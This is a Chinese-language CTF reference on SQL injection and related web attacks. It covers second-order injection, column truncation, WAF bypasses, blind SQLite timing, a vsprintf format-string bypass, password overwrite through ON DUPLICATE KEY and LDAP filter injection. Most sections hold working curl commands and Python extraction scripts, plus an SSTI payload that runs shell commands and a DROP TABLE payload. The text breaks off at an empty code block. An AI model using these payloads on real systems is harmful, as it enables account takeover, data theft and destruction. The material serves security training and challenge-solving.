# CTF Web - SQL 注入技术

面向 CTF 挑战的全面 SQL 注入技术。关于其他服务端攻击（SSTI、SSRF、XXE、命令注入、GraphQL），参见 [server-side.md](server-side.md)。

## 目录
- [反斜杠转义引号绕过](#backslash-escape-quote-bypass)
- [用于引号绕过的十六进制编码](#hex-encoding-for-quote-bypass)
- [二阶 SQL 注入](#second-order-sql-injection)
- [SQLi LIKE 字符暴力破解](#sqli-like-character-brute-force)
- [MySQL 列截断（VolgaCTF 2014）](#mysql-column-truncation-volgactf-2014)
- [SQLi 到 SSTI 链](#sqli-to-ssti-chain)
- [MySQL information_schema.processList 技巧](#mysql-information_schemaprocesslist-trick)
- [经由 XML 实体编码的 WAF 绕过（Crypto-Cat）](#waf-bypass-via-xml-entity-encoding-crypto-cat)
- [经由 EXIF 元数据注入的 SQLi（29c3 CTF 2012）](#sqli-via-exif-metadata-injection-29c3-ctf-2012)
- [Shift-JIS 编码 SQL 注入（Boston Key Party 2016）](#shift-jis-encoding-sql-injection-boston-key-party-2016)
- [经由二维码输入的 SQL 注入（H4ckIT CTF 2016）](#sql-injection-via-qr-code-input-h4ckit-ctf-2016)
- [SQL 双写关键字过滤绕过（DefCamp CTF 2016）](#sql-double-keyword-filter-bypass-defcamp-ctf-2016)
- [用于双值注入的 MySQL 会话变量（MeePwn CTF 2017）](#mysql-session-variable-for-dual-value-injection-meepwn-ctf-2017)
- [PHP PCRE 回溯上限 WAF 绕过（SECUINSIDE 2017）](#php-pcre-backtrack-limit-waf-bypass-secuinside-2017)
- [information_schema.processlist 竞争条件泄露（SECUINSIDE 2017）](#information_schemaprocesslist-race-condition-leak-secuinside-2017)
- [SQL BETWEEN 运算符恒真绕过（DefCamp 2017）](#sql-between-operator-tautology-bypass-defcamp-2017)
- [配合 PROCEDURE ANALYSE() 的 Host 头 SQL 注入（DefCamp 2017，仅 MySQL ≤5.7 / MariaDB）](#host-header-sql-injection-with-procedure-analyse-defcamp-2017-mysql-57-mariadb-only)
- [经由 randomblob() 计时的 SQLite 盲注（SECCON 2017）](#sqlite-blind-sqli-via-randomblob-timing-seccon-2017)
- [vsprintf 双重准备格式字符串 SQLi（AceBear 2018）](#vsprintf-double-prepare-format-string-sqli-acebear-2018)
- [SQL INSERT ON DUPLICATE KEY UPDATE 密码覆盖（Midnight Sun CTF 2018）](#sql-insert-on-duplicate-key-update-password-overwrite-midnight-sun-ctf-2018)
- [作为 information_schema 替代的 MySQL innodb_table_stats（N1CTF 2018）](#mysql-innodb_table_stats-as-information_schema-alternative-n1ctf-2018)
- [SQLi 内联注释多字段拆分（picoCTF 2018）](#sqli-inline-comment-multi-field-split-picoctf-2018)
- [PHP 全角美元符号正则锚点绕过（Hack.lu CTF 2018）](#php-full-width-dollar-regex-anchor-bypass-hacklu-ctf-2018)
- [MySQL REGEXP 逐字节 oracle + 反引号注释绕过（BSides Delhi 2018）](#mysql-regexp-byte-by-byte-oracle--backtick-comment-bypass-bsides-delhi-2018)
- [带通配符注入的 LDAP 过滤器逃逸（CSAW 2018）](#ldap-filter-breakout-with-wildcard-injection-csaw-2018)
- [ExpressionEngine FileManager ORDER BY 排序键 SQLi（35C3 2018）](#expressionengine-filemanager-order-by-sort-key-sqli-35c3-2018)
- [PHP parse_str() 变量注入（TokyoWesterns 2018）](#php-parse_str-variable-injection-tokyowesterns-2018)
- [经由 X-Forwarded-For 的 SQLite UNION 配合 PHPSESSID oracle（NCSC 2019）](#sqlite-union-via-x-forwarded-for-with-phpsessid-oracle-ncsc-2019)
- [引号相邻的 UNION 关键字过滤绕过（TAMUctf 2019）](#quote-adjacent-union-keyword-filter-bypass-tamuctf-2019)

---

## 反斜杠转义引号绕过
```bash
# Query: SELECT * FROM users WHERE username='$user' AND password='$pass'
# With username=\ : WHERE username='\' AND password='...'
curl -X POST http://target/login -d 'username=\&password= OR 1=1-- '
curl -X POST http://target/login -d 'username=\&password=UNION SELECT value,2 FROM flag-- '
```

## 用于引号绕过的十六进制编码
```sql
SELECT 0x6d656f77;  -- Returns 'meow'
-- Combined with UNION for SSTI injection:
username=asd\&password=) union select 1, 0x7b7b73656c662e5f5f696e69745f5f7d7d#
```

## 二阶 SQL 注入
**模式（Second Breakfast）：** 在注册时向用户名注入 SQL，在查看资料时触发。
1. 使用恶意用户名注册：`' UNION select flag, CURRENT_TIMESTAMP from flags where 'a'='a`
2. 正常登录
3. 查看资料 → 注入的 SQL 在使用已存储用户名的查询中执行

```python
import requests

s = requests.Session()

# Step 1: Store malicious payload (safely escaped during INSERT)
s.post("https://target.com/register", data={
    "username": "admin'-- -",
    "password": "anything"
})

# Step 2: Trigger — payload retrieved from DB and used unsafely
# Common triggers: password change, profile update, search using stored value
s.post("https://target.com/change-password", data={
    "old_password": "anything",
    "new_password": "hacked"
})
# UPDATE users SET password='hacked' WHERE username='admin'-- -'
# Result: admin password changed
```

**关键洞察：** 二阶 SQLi 发生在输入被安全存储、但之后被取出并在未转义的情况下用于新查询时。寻找注册→资料更新流程、被用于查询的已存储偏好，或任何从数据库读回用户可控数据的功能。

## SQLi LIKE 字符暴力破解
```python
password = ""
for pos in range(length):
    for c in string.printable:
        payload = f"' OR password LIKE '{password}{c}%' --"
        if oracle(payload):
            password += c; break
```

## MySQL 列截断（VolgaCTF 2014）

**模式：** 由 MySQL `VARCHAR(N)` 支撑的注册表单。MySQL 会静默截断超过 N 个字符的字符串，并在字符串比较中忽略尾随空格。注册为 `"admin" + spaces + junk` 可创建一条重复的 "admin" 行，其密码由攻击者控制。

```bash
# VARCHAR(20) column — pad "admin" (5 chars) to exceed column width
# MySQL truncates to "admin               " → matches "admin" in comparisons

# Register duplicate admin with attacker password
curl -X POST http://target/register -d \
  'login=admin%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20x&password=attacker123'

# Login as admin with attacker password
curl -X POST http://target/login -d 'login=admin&password=attacker123'
```

**为什么有效：**
1. MySQL 的 `VARCHAR(N)` 在 INSERT 时把输入截断为 N 个字符
2. MySQL 在 `=` 比较中忽略尾随空格（SQL 标准的 PAD SPACE 行为）
3. `"admin" + 50 spaces + "x"` 被截断为 `"admin" + spaces` → 匹配 `"admin"`
4. 应用现在有两行匹配 "admin" —— 原始行与攻击者的行

**关键洞察：** MySQL 的 PAD SPACE 排序规则意味着 `"admin" = "admin     "` 求值为真。结合静默的 `VARCHAR` 截断，注册一个补了空格的用户名会创建第二个账户，应用会把它当作原始的 admin。这绕过了使用 `WHERE username = ?` 的注册重复检查（因为补空格后的版本在截断前并非精确匹配）。在 MySQL 8.0+ 中通过 `NO_PAD` 排序规则修复。

## SQLi 到 SSTI 链
当 SQLi 结果被渲染进模板时：
```python
payload = "{{self.__init__.__globals__.__builtins__.__import__('os').popen('/readflag').read()}}"
hex_payload = '0x' + payload.encode().hex()
# Final: username=x\&password=) union select 1, {hex_payload}#
```

## MySQL information_schema.processList 技巧
```sql
SELECT info FROM information_schema.processList WHERE id=connection_id()
SELECT substring(info, 315, 579) FROM information_schema.processList WHERE id=connection_id()
```

## 经由 XML 实体编码的 WAF 绕过（Crypto-Cat）
当 SQL 关键字（`UNION`、`SELECT`）被 WAF 拦截时，把它们编码为 XML 十六进制字符引用。XML 解析器会在 SQL 引擎处理查询之前解码实体：
```xml
<storeId>
  1 &#x55;&#x4e;&#x49;&#x4f;&#x4e; &#x53;&#x45;&#x4c;&#x45;&#x43;&#x54; username &#x46;&#x52;&#x4f;&#x4d; users
</storeId>
```
经过 XML 处理后，这会解码为 `1 UNION SELECT username FROM users`。

**编码参考：**
| 关键字 | XML 十六进制实体 |
|---------|-----------------|
| UNION | `&#x55;&#x4e;&#x49;&#x4f;&#x4e;` |
| SELECT | `&#x53;&#x45;&#x4c;&#x45;&#x43;&#x54;` |
| FROM | `&#x46;&#x52;&#x4f;&#x4d;` |
| WHERE | `&#x57;&#x48;&#x45;&#x52;&#x45;` |

**关键洞察：** WAF 检查原始 XML 字节并拦截关键字模式，但 XML 解析器会在把值传给 SQL 层之前解码 `&#xNN;` 实体。任何接受 XML 输入的端点（SOAP、带 XML 体的 REST、库存检查 API）都是候选。

**配合 sqlmap：** 使用 `hexentities` tamper 脚本。为防止实体的 `&amp;` 双重编码，修改 `sqlmap/lib/request/connect.py`。

## 经由 EXIF 元数据注入的 SQLi（29c3 CTF 2012）

**模式：** 应用从上传的图片中提取 EXIF 元数据（例如 Comment、Artist、Description、Copyright），并把值未经净化地插入 SQL 查询。嵌入在 EXIF 字段中的 SQL payload 可绕过只检查 HTTP 请求体和 URL 参数的 WAF。

**向 EXIF 字段注入 SQL：**
```bash
# Set EXIF Comment field to SQL payload
exiftool -Comment="' UNION SELECT password FROM users--" image.jpg

# Other injectable EXIF fields
exiftool -Artist="' OR 1=1--" image.jpg
exiftool -ImageDescription="'; DROP TABLE uploads;--" image.jpg
exiftool -Copyright="' UNION SELECT flag FROM flags--" image.jpg

# XMP metadata (often parsed by web applications)
exiftool -XMP-dc:Description="' UNION SELECT 1,2,3--" image.jpg
```

**关键洞察：** 图片画廊、照片管理应用以及任何存储或展示 EXIF 数据的上传端点，都可能把元数据直接送入 SQL 查询。WAF 和输入过滤器通常检查表单字段与 URL 参数，但不检查二进制文件内容。除非应用显式剥离元数据（例如使用 `exiftool -all=`），否则 EXIF 字段在重新编码后依然存在。

**检测：** 上传后会展示元数据（相机型号、描述、位置）的上传端点。检查 EXIF 字段中的特殊字符是否会在响应中引发 SQL 错误。

## Shift-JIS 编码 SQL 注入（Boston Key Party 2016）

多字节编码不匹配可绕过转义函数。在 Shift-JIS 中，日元符号（`\u00a5`）映射到反斜杠 `0x5c`。自定义转义函数会在日元符号后添加反斜杠，但在 Shift-JIS 语境下 `\u00a5\` 变成 `\\`，从而让引号未被转义：

```javascript
socket.send('{"type":"get_answer","answer":"\\u00a5\\" OR 1=1 -- "}')
```

**关键洞察：** 转义层（Unicode）与数据库层（Shift-JIS）之间的字符集不匹配会击败自定义转义例程。寻找使用非 UTF-8 字符编码（Shift-JIS、EUC-JP、GBK）的应用，其中多字节字符的尾字节包含 `0x5c`（反斜杠）。

## 经由二维码输入的 SQL 注入（H4ckIT CTF 2016）

解码二维码并将内容用于 SQL 查询的应用，会通过二维码图片本身形成注入载体。

```python
import qrcode
import base64
import requests

# Generate QR code containing SQL injection payload
# Spaces may be filtered - use tabs instead
payload = "'\tunion\tselect\tsecret_field\tfrom\tmessages\twhere\tsecret_field\tlike\t'%flag%"

# Some apps use reversed base64: encode, reverse, then QR-encode
encoded = base64.b64encode(payload.encode()).decode().strip()
# reversed_encoded = encoded[::-1]  # if app reverses base64

# Generate QR code image
img = qrcode.make(payload)
img.save("sqli_qr.png")

# Upload QR code to target application
files = {'qr': open('sqli_qr.png', 'rb')}
r = requests.post('http://target/scan', files=files)
```

**关键洞察：** 二维码常被视为“安全”输入。当解码后的二维码内容流入 SQL 查询时，标准 SQLi 技术仍然适用，只是在空格过滤生效时用制表符（`\t`）代替空格。QR 编码增加了一层混淆，可能绕过 WAF。

## SQL 双写关键字过滤绕过（DefCamp CTF 2016）

绕过那些只做单次移除的 SQL 关键字过滤器：把关键字嵌套在自身内部，这样移除后就会显现出原关键字。

```text
# Filter removes "select" once from input
# Payload: sselectelect -> after removal -> select

# Full injection with nested keywords:
), ((selselectect * frofromm (seselectlect load_load_filefile('/flag')) as a limit 0, 1), '2') #

# Common nested bypass patterns:
# "select" blocked: sselectelect, seLselectECT
# "union"  blocked: ununionion
# "from"   blocked: frofromm
# "where"  blocked: whewherere
# "load_file" blocked: load_load_filefile
# "and"    blocked: aandnd
# "or"     blocked: oorr
```

**关键洞察：** 只替换/移除一次 SQL 关键字的单次过滤器很容易被把关键字嵌入自身的方式绕过。外层字符在移除后幸存，重组出被禁止的关键字。始终测试过滤器是迭代运行还是只运行一次。

## 用于双值注入的 MySQL 会话变量（MeePwn CTF 2017）

当同一个 SQL 参数在单个数据库连接内的两个顺序查询中被求值时，MySQL 会话变量（`@var:=`）可以在每次求值时返回不同的值。

```sql
-- First eval returns 2, second returns 1
case when @wurst is null then @wurst:=2 else @wurst:=@wurst-1 end
```

**示例场景：**
```sql
-- Application runs two queries with the same injected parameter:
-- Query 1: SELECT * FROM users WHERE role = [INJECTION]
-- Query 2: INSERT INTO log (action) VALUES ([INJECTION])
-- Need role=2 for admin in Query 1, but action=1 to avoid alert in Query 2

-- Injection:
' OR role = (case when @w is null then @w:=2 else @w:=@w-1 end) --
```

**关键洞察：** 会话变量在同一连接的查询之间持续存在。利用 `CASE WHEN @var IS NULL` 在首次使用时初始化，在后续使用时变化，使单个注入点能够满足顺序查询中的不同条件。当同一用户输入被插值到顺序执行的多个 SQL 语句中时，这非常有用。

## PHP PCRE 回溯上限 WAF 绕过（SECUINSIDE 2017）

当超过 PCRE 回溯上限时，PHP 的 `preg_match()` 会静默返回 `false`（而非 `0`）。向输入追加 100 万以上字符会强制回溯超过默认上限（1,000,000），导致正则匹配失败。

```python
# Bypass preg_match WAF by exceeding backtrack limit
payload = "union select 1,2,3-- " + "a" * 1000001
# preg_match returns false (error) instead of 0 (no match)
# Most PHP code checks: if (!preg_match(...)) { allow; }
```

```php
// Vulnerable WAF pattern:
if (!preg_match('/union|select|from/i', $_GET['input'])) {
    // preg_match returns false on backtrack overflow
    // !false === true → WAF bypassed
    $result = mysql_query("SELECT * FROM data WHERE id = " . $_GET['input']);
}
```

**关键洞察：** PHP 的 PCRE 回溯上限（`pcre.backtrack_limit`，默认 100 万）会导致 `preg_match()` 在溢出时返回 `false`，而由于松散比较（`!false == true`），许多 WAF 会把它当作“无匹配”。修复方式是检查 `preg_match() === 0`（严格比较），而不是 `!preg_match()`。这对 PHP 中任何对返回值使用松散比较的正则 WAF 都有效。

## information_schema.processlist 竞争条件泄露（SECUINSIDE 2017）

对并发请求进行竞争式 SQL 注入，从 `information_schema.processlist` 中泄露数据，它会显示当前正在执行的查询，其中包括加密密钥等敏感值。

```sql
-- Leak AES key from concurrent query via processlist
union select 1,(select INFO from information_schema.processlist
  where INFO like 0x256465637279707425),3,4 from board
-- The '%decrypt%' hex pattern matches the concurrent query containing the key
```

```python
import requests
import threading

# Race condition: fire injection while the app is running a sensitive query
def trigger_sensitive_query():
    """Application query that contains the AES key"""
    requests.get("http://target/decrypt?data=encrypted_blob")

def leak_processlist():
    """Injection that reads from processlist"""
    payload = "1 union select 1,(select INFO from information_schema.processlist where INFO like 0x256465637279707425),3,4-- "
    r = requests.get(f"http://target/search?id={payload}")
    if "AES_DECRYPT" in r.text:
        print(f"Leaked: {r.text}")

# Fire both concurrently
for _ in range(100):
    t1 = threading.Thread(target=trigger_sensitive_query)
    t2 = threading.Thread(target=leak_processlist)
    t1.start()
    t2.start()
    t1.join()
    t2.join()
```

**关键洞察：** `information_schema.processlist.INFO` 暴露 MySQL 服务器上所有当前正在运行的查询的完整 SQL 文本。通过让注入查询与引用敏感信息的并发应用查询竞争，可以从进程列表中捕获这些敏感信息。这扩展了已有的 `information_schema.processList` 技巧，加入了计时/竞争组件，以捕获那些只在执行期间可见的、包含敏感信息（加密密钥、密码）的瞬态查询。

---

## SQL BETWEEN 运算符恒真绕过（DefCamp 2017）

**模式：** 当 WAF 拦截比较运算符（`=`、`<`、`>`）和数字字面量时，使用 `id BETWEEN id AND id` 作为恒真式。两个边界都是列引用（而非被过滤的字面量），并且由于值始终介于自身与自身之间，该表达式恒为真。

```sql
-- Blocked by WAF: digits and comparison operators filtered
-- id=1 → blocked, id>0 → blocked, 1=1 → blocked

-- BETWEEN with column names as bounds (always true):
id BETWEEN id AND id           -- semantically: id <= id AND id >= id → always true

-- Full bypass with UNION:
' OR id BETWEEN id AND id UNION SELECT flag,2,3 FROM flags--

-- When even UNION is blocked, use with conditional:
id BETWEEN id AND id AND (SELECT SUBSTR(flag,1,1) FROM flags) BETWEEN 'a' AND 'z'
```

```python
import requests

def sqli_between(position, low_char, high_char):
    """Binary search using BETWEEN for character-by-character extraction."""
    payload = (
        f"' OR id BETWEEN id AND id "
        f"AND SUBSTR((SELECT flag FROM flags LIMIT 1),{position},1) "
        f"BETWEEN '{low_char}' AND '{high_char}'-- "
    )
    r = requests.get("http://target/item", params={"id": payload})
    return "result" in r.text   # truthy response = condition matched
```

**当 `information_schema` 被拦截时结合模式枚举：**
```sql
-- PROCEDURE ANALYSE() as alternative on MySQL ≤5.7 / MariaDB (see next technique)
SELECT * FROM users WHERE id BETWEEN id AND id PROCEDURE ANALYSE()
```

**关键洞察：** 两端都为同一列的 SQL `BETWEEN col AND col` 在语义上是恒真式，但在语法上避开了数字和比较运算符的特征。当数字字面量和 `=`/`<`/`>` 被过滤时，可结合字符串列引用进行盲注提取。

---

## 配合 PROCEDURE ANALYSE() 的 Host 头 SQL 注入（DefCamp 2017，仅 MySQL ≤5.7 / MariaDB）

**模式：** HTTP `Host` 头未经净化就被用于 SQL 查询（例如记录访问或解析虚拟主机）。由于 WAF 很少测试 Host，标准注入技术即可奏效。当 `information_schema` 被拦截时，MySQL 的 `PROCEDURE ANALYSE()` 提供表和列枚举（仅 MySQL ≤5.7 / MariaDB —— 在 MySQL 8.0.1 中已移除）。

```bash
# Test: inject into Host header
curl -H "Host: ' OR '1'='1'--" http://target/
# If response differs → Host header is injected into SQL

# UNION injection via Host header:
curl -H "Host: ' UNION SELECT table_name,2,3 FROM information_schema.tables-- " http://target/

# When information_schema is blocked, append PROCEDURE ANALYSE() to the running query:
curl -H "Host: ' PROCEDURE ANALYSE()-- " http://target/
# PROCEDURE ANALYSE() analyses the result set and returns column metadata, leaking column names
```

```python
import requests

TARGET = "http://target/"

def host_sqli(payload):
    r = requests.get(TARGET, headers={"Host": payload})
    return r.text

# Enumerate columns via PROCEDURE ANALYSE() when information_schema blocked:
# No UNION column-count matching needed — it analyses the app query's own result set
result = host_sqli("' PROCEDURE ANALYSE()-- ")
print(result)

# PROCEDURE ANALYSE() output includes: field names, min/max values, optimal data type
# This leaks column names, row counts, and sample values
```

**PROCEDURE ANALYSE() 输出结构：**
```sql
-- Returns rows like:
-- Field_name: database.table.column
-- Min_value / Max_value: actual data ranges
-- Optimal_fieldtype: suggested column type
-- The "Field_name" column leaks fully qualified column names: db.table.column
```

**其他 Host 头注入载体：**
```text
X-Forwarded-For      # logged to DB as client IP
X-Real-IP            # same
User-Agent           # logged for analytics
Referer              # logged for referral tracking
```

**关键洞察：** `PROCEDURE ANALYSE()` 是用于模式枚举的 `information_schema` 遗留替代品（仅 MySQL ≤5.7 / MariaDB，在 MySQL 8.0.1 中已移除）—— 它会分析结果集并返回列元数据。在 MySQL 8+ 上，改用 `mysql.innodb_table_stats`（见下文“作为 information_schema 替代的 MySQL innodb_table_stats”）。Host 头注入常被 WAF 和开发者忽视，因为它不是典型的用户输入字段，但它经常流入用于日志、虚拟主机或分析的 SQL 查询。

---

## 经由 randomblob() 计时的 SQLite 盲注（SECCON 2017）

**模式：** SQLite 没有 `SLEEP()` 函数。使用 `randomblob(N)` 作为基于时间的盲注原语 —— 生成大块随机 blob 会产生与参数大小成正比的可测量延迟。

```sql
-- Basic time-based blind test: if the condition is true, randomblob() introduces delay
admin' and 1=randomblob(300000000)--

-- Character-by-character password extraction via LIKE:
admin' and password like 'f%' and 1=randomblob(300000000)--
admin' and password like 'fl%' and 1=randomblob(300000000)--
admin' and password like 'fla%' and 1=randomblob(300000000)--
admin' and password like 'flag%' and 1=randomblob(300000000)--
```

```python
import requests
import time
import string

url = "http://target/login"
known = ""

for pos in range(32):
    for c in string.ascii_lowercase + string.digits + "_{}":
        payload = f"admin' and password like '{known}{c}%' and 1=randomblob(300000000)--"
        start = time.time()
        requests.post(url, data={"username": payload, "password": "x"})
        elapsed = time.time() - start
        if elapsed > 2.0:  # threshold: randomblob(300M) takes ~2-3 seconds
            known += c
            print(f"Found: {known}")
            break
```

**关键洞察：** `randomblob()` 生成与参数大小成正比的随机数据，产生可测量的延迟。这是 SQLite 中 MySQL `SLEEP()` 或 PostgreSQL `pg_sleep()` 的等价物。根据服务器性能调整参数（例如 `300000000`）以获得可靠的计时差异。其他 SQLite 延迟替代方案包括 `zeroblob()` 和递归 CTE，但 `randomblob()` 最为可靠。

---

## vsprintf 双重准备格式字符串 SQLi（AceBear 2018）

**模式：** 当用户输入两次通过 `vsprintf()`（一次用于格式化，一次用于构建查询）时，第一遍中的 `%1$c` 等格式说明符会产生绕过字符串层转义的字符。整数 `39` 转换为 ASCII `'`（单引号），由 `%c` 完成这一转换，从而击败 `mysqli_real_escape_string`。

```text
# Attack parameters:
username=39&password=%1$c+or+1=1--+-

# Server-side processing:
# 1. Input is escaped: mysqli_real_escape_string has nothing to escape in "39" or "%1$c or 1=1-- -"
# 2. vsprintf processes the query template:
#    vsprintf("SELECT * FROM users WHERE user='%1$c or 1=1-- -' AND pass='%s'", [39, ...])
# 3. %1$c converts argument 39 → chr(39) → ' (single quote)
# 4. Result: WHERE user='' or 1=1-- -' AND pass='...'
#    → authentication bypass
```

```python
import requests

# Step 1: Bypass login
r = requests.post("http://target/login", data={
    "username": "39",
    "password": "%1$c or 1=1-- -"
})

# Step 2: Extract data with UNION
r = requests.post("http://target/login", data={
    "username": "39",
    "password": "%1$c union select 1,group_concat(flag),3 from flags-- -"
})
```

**关键洞察：** `%c` 在 `vsprintf` 中会把整数转换为字符，从而绕过字符串层转义。如果用户输入两次经过 `vsprintf`（一次格式化，一次构建查询），第一遍输入中的格式说明符会在第二遍变成 SQL 注入载体。关键技巧是把 `39`（单引号的 ASCII 码）作为一个参数发送，把 `%1$c` 作为另一个参数，以字符方式引用该参数。寻找把 `sprintf`/`vsprintf` 与查询构造串联的 PHP 代码。

---

### SQL INSERT ON DUPLICATE KEY UPDATE 密码覆盖（Midnight Sun CTF 2018）

**模式：** 当你能注入 INSERT 语句但 SELECT 被收回权限时，使用 MySQL 的 `ON DUPLICATE KEY UPDATE` 子句覆盖已有用户的密码。当 INSERT 会违反 UNIQUE 约束时该子句触发，转而更新已有行。

```sql
-- Vulnerable INSERT:
INSERT INTO users (id, username, password) VALUES ('', 'USER_INPUT', 'PASS_INPUT')

-- Injection in username field:
'),('','root','z')ON DUPLICATE KEY UPDATE password='l'#

-- Resulting query:
INSERT INTO users (id, username, password) VALUES ('', ''),('','root','z')ON DUPLICATE KEY UPDATE password='l'#', 'PASS_INPUT')
-- This inserts a row for 'root' and when the UNIQUE constraint on username conflicts,
-- it updates the existing root user's password to 'l'
```

```python
import requests

# Overwrite the root user's password via ON DUPLICATE KEY UPDATE
payload_username = "'),('','root','z')ON DUPLICATE KEY UPDATE password='hacked'#"
r = requests.post("http://target/register", data={
    "username": payload_username,
    "password": "anything"
})

# Now login as root with the overwritten password
r = requests.post("http://target/login", data={
    "username": "root",
    "password": "hacked"
})
print(r.text)
```

**关键洞察：** INSERT 语句中的 MySQL `ON DUPLICATE KEY UPDATE` 子句可以在 UNIQUE 约束冲突时修改已有行，从而无需 SELECT 权限即可实现密码覆盖。当数据库用户拥有 INSERT 但没有 SELECT 权限、导致传统基于 UNION 的提取不可行时，这尤其有用。寻找带可注入 INSERT 查询的注册或用户创建端点。

---

### 作为 information_schema 替代的 MySQL innodb_table_stats（N1CTF 2018）

**模式：** 当 WAF 拦截对 `information_schema` 的访问时，使用 `mysql.innodb_table_stats` 枚举数据库名和表名。该系统表包含 InnoDB 表的元数据，通常不在 WAF 规则中。

```sql
-- Direct query (if not blind):
SELECT group_concat(table_name) FROM mysql.innodb_table_stats WHERE database_name=database()

-- Also available:
SELECT group_concat(database_name) FROM mysql.innodb_table_stats
```

```python
# Boolean-based blind extraction via innodb_table_stats:
import requests
import string

def blind_extract(url):
    result = ""
    for pos in range(1, 100):
        found = False
        for char in string.ascii_lowercase + string.digits + "_,":
            payload = (
                "'or(if(1,(select(substr((select(group_concat(table_name))"
                f" from mysql.innodb_table_stats where database_name=database()),{pos},1))"
                f"='{char}'),1)=1)#"
            )
            r = requests.post(url, data={"input": payload})
            if "success" in r.text:  # adjust oracle condition
                result += char
                found = True
                print(f"[+] Extracted so far: {result}")
                break
        if not found:
            break
    return result

tables = blind_extract("http://target/search")
print(f"Tables: {tables}")
```

**其他可绕过 WAF 的元数据来源：**
```sql
-- mysql.innodb_table_stats: database_name, table_name
-- mysql.innodb_index_stats: database_name, table_name, index_name
-- sys.schema_table_statistics: table_schema, table_name (MySQL 5.7+)
-- sys.x$schema_table_statistics: same, less formatting
```

**关键洞察：** `mysql.innodb_table_stats` 包含 `database_name` 和 `table_name` 列，在 `information_schema` 访问被 WAF 规则过滤时提供了另一种元数据来源。与 `information_schema` 不同，它只跟踪 InnoDB 表（不含列名），因此在找到表之后，需结合基于错误或盲注的技术来发现列名。

---

## SQLi 内联注释多字段拆分（picoCTF 2018）

**模式：** 正则过滤器检查用户名字段，但密码字段未经过滤。在用户名中开始一个 MySQL 内联注释 `/*`，并在密码中闭合它 `*/`，把注入拆分到两个字段，使任何单个字段都不会单独触发过滤器。

```text
# Vulnerable query (after PHP concatenation):
SELECT * FROM users WHERE name='<username>' AND password='<password>'

# Payload:
username = '/*
password = */ OR 1=1 --

# Final query MySQL sees:
SELECT * FROM users WHERE name='/*' AND password='*/ OR 1=1 -- '
# After comment removal:
SELECT * FROM users WHERE name=' OR 1=1 -- '
```

```python
import requests
r = requests.post("http://target/login", data={
    "username": "'/*",
    "password": "*/ OR 1=1 -- "
})
```

**关键洞察：** 当过滤器在插值之前而非之后运行时，MySQL 的 `/* ... */` 注释可以跨越字符串定界符和字段边界。任何一次只校验一个字段的校验器都会漏掉完整的注入字符串。当黑名单命中用户名正则，而密码字段被渲染进同一查询时，就把 payload 拆分到两个输入中。

**参考：** picoCTF 2018 — THE VAULT, writeup 11747

---

## PHP 全角美元符号正则锚点绕过（Hack.lu CTF 2018）

**模式：** PHP 正则 `/^\d+＄/` 使用了 Unicode 全角美元符号（`＄`，U+FF04）而不是 ASCII `$`。PCRE 把全角字符当作字面量，因此不存在字符串结尾锚点，即使有尾随垃圾也能匹配成功。

```php
// Vulnerable check
if (preg_match('/^\d+＄/', $input)) { /* accepted */ }

// Payload passes validation and later triggers long-string handling
$_GET['key2'] = '1337＄' . str_repeat('a', 50);
```

```bash
curl "http://target/?key2=1337%EF%BC%84$(python3 -c 'print("a"*50)')"
```

**关键洞察：** 始终按码点而非外观来比较正则特殊字符。`$`、`^`、`.`、`[`、`]`、`*`、`+`、`?`、`(`、`)` 的 Unicode 形近字符在 PCRE 中是字面量，会静默降级模式。在信任过滤器中的每个锚点之前，用 `hexdump -C` 检查它。

**参考：** Hack.lu CTF 2018 — Baby PHP, writeup 11846

---

## MySQL REGEXP 逐字节 oracle + 反引号注释绕过（BSides Delhi 2018）

**模式：** WAF 拦截 `|`、`-`、`\`、`#`、`and`、`if`、`where`、`concat`、`insert`、`having` 和 `sleep`，但放过 `REGEXP` 和反引号标识符。使用反引号定界的注释 `/**/` 替代空格，并使用 `REGEXP` 作为布尔 oracle，逐字符匹配锚定前缀。在旧版 PHP/MySQL 组合中，结尾的空字节会终止查询并丢弃周围的单引号。

```text
# Blacklist (partial): | - \ ( ) # and if database where concat insert having sleep

# Oracle query:
/?user=`\`&pw=`||pw/**/REGEXP/**/%22^1%22;%00

# Iteratively extend the regex prefix:
^1 → ^17 → ^172 → ^1729 ...
```

```python
import requests, string
URL = "http://target/"
prefix = ""
charset = string.ascii_letters + string.digits + "{}_"
while True:
    for c in charset:
        pw = f"`||pw/**/REGEXP/**/\"^{prefix+c}\";\x00"
        r = requests.get(URL, params={"user": "`\\`", "pw": pw})
        if "Welcome" in r.text:
            prefix += c
            print(prefix)
            break
    else:
        break
```

**关键洞察：** `REGEXP` 很少出现在 WAF 关键字列表中，并支持锚点（`^`、`$`）和字符类，无需 `AND`、`IF` 或 `SUBSTRING` 就能构成完整的逐字节 oracle。反引号列引用绕过空格剥离，因为 `/**/` 注释无需空格即可分隔 token。在仍然认可内嵌 NUL 的 MySQL 客户端中，payload 之后的空字节会提前截断 SQL 字符串。

**参考：** BSides Delhi CTF 2018 — Old School SQL, writeup 11953

---

## 带通配符注入的 LDAP 过滤器逃逸（CSAW 2018）

**模式：** LDAP 搜索过滤器 `(&(GivenName=<input>)(!(GivenName=Flag)))` 对用户输入插值时未转义括号或通配符。注入 `*))(|(uid=*` 可闭合第一个子句、打开一个析取，并匹配所有条目 —— 包括被阻止的 `Flag` 账户。

```text
# Original filter
(&(GivenName=Alice)(!(GivenName=Flag)))

# Injected input: *))(|(uid=*
# Resulting filter
(&(GivenName=*))(|(uid=*)(!(GivenName=Flag)))

# The `&` now only sees (GivenName=*), and the trailing disjunction + leftover
# negation become ignored extra filter components.
```

```python
import requests
r = requests.get("http://target/search", params={"name": "*))(|(uid=*"})
print(r.text)
```

**关键洞察：** LDAP 过滤器使用前缀记法的布尔树：`&` / `|` / `!` 后跟带括号的子项。未转义且包含 `)`、`(`、`*` 或 `\` 的用户输入让攻击者可以重新平衡该树。常见 payload：`*)(uid=*`（OR 通配符）、`*))(&(1=1)`（强制为真）、`foo)(|(password=*)`（枚举记录）。在服务端使用 `\28`、`\29`、`\2a`、`\5c` 进行转义。

**参考：** CSAW CTF Qualification Round 2018 — ldab, writeup 11207

---

## PHP parse_str() 变量注入（TokyoWesterns 2018）

**模式：** PHP 的 `parse_str($str)` —— 不传结果数组调用时 —— 会把查询字符串中的每个键都写为当前作用域的局部变量。攻击者控制的键会覆盖认证变量，例如脚本会与预计算哈希比较的 `$hashed_password`。

```php
// Vulnerable
parse_str($_SERVER['QUERY_STRING']);  // $hashed_password ← attacker input
if (md5($password) === $hashed_password) { login(); }

// Safe form
parse_str($_SERVER['QUERY_STRING'], $params);
```

```bash
